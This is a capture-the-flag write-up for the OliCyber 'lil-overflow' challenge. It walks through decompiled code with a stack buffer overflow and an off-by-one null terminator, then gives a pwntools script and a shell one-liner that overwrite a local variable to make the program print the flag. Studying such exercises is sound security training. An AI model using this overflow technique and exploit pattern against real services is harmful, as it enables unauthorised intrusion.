# lil-overflow

| | |
|---|---|
| **Section** | OliCyber 2023 Training Camp 3 |
| **Category** | binary |
| **Solves** | 197 |

## Overview

The service asks for a name and then decides whether to print the flag. The description jokes about a citofono: saying “It's me, let me in” is not enough, because the program checks a specific value on the stack.

IDA shows a very small `main`:

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char buf[32]; // [rsp+10h] [rbp-40h] BYREF
  int v7;       // [rsp+38h] [rbp-18h]

  v7 = 0;
  puts("Hello, what's your name?");
  buf[(int)(read(0, buf, 0x100) - 1)] = 0;
  printf("Hello %s, ", buf);

  if ( v7 == 95099824 )
    printf("the flag is %s\n", getenv("FLAG"));
  else
    puts("no flag for you >:(");

  return 0;
}
```

`read` reads up to `0x100` bytes into a 32-byte buffer, so the input can overflow into the local variables. The target is `v7`, which starts at `0` and is compared with `95099824`. This is not a return-address overwrite: the goal is to change that single 4-byte local.

## Solve

The IDA stack layout shows the distance between the buffer and the variable:

```text
rbp-0x40  buf[32]
rbp-0x20  var_20 (8 bytes)
rbp-0x18  v7
rbp-0x08  stack canary
```

From `buf` to `v7` there are `0x28 = 40` bytes: 32 bytes of the buffer plus the 8-byte `var_20` slot. The value `95099824` is `0x05AB1BB0`, which in little-endian is:

```text
b0 1b ab 05
```

The payload is therefore 40 bytes of padding followed by the 4-byte value.

There is one important detail: the program does

```c
buf[read(0, buf, 0x100) - 1] = 0;
```

so the last byte of the input is always replaced with a null byte. If the payload ends exactly with the `\x05` of `v7`, that byte becomes `\x00` and the comparison fails. An extra byte is needed after the value; the null terminator lands on that byte instead.

The final script is just a few lines:

```python
from pwn import *

chall = remote("lil-overflow.challs.olicyber.it", 34002)
chall.sendline(b"A" * 40 + p32(95099824))
chall.interactive()
```

`sendline` appends a newline, which acts as the extra byte consumed by `buf[read(...) - 1] = 0`. The 4-byte value stays intact. `p32(95099824)` is equivalent to `struct.pack("<I", 95099824)`.

Locally I tested the same payload with an explicit extra `A`:

```bash
python3 -c "import sys, struct; sys.stdout.buffer.write(b'A'*40 + struct.pack('<I', 95099824) + b'A')" | ./lilof
```

The check passed and the program tried to read `FLAG` from the environment:

```text
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA..., the flag is (null)
```

`(null)` only means that `FLAG` is not set locally. On the remote service the same input prints the flag:

```text
flag{████…}
```

The canary at `rbp-0x08` is never touched: the payload stops at `v7`, so no canary leak or return-address overwrite is needed. The whole challenge is an off-by-one in the null terminator on top of a small stack overflow.
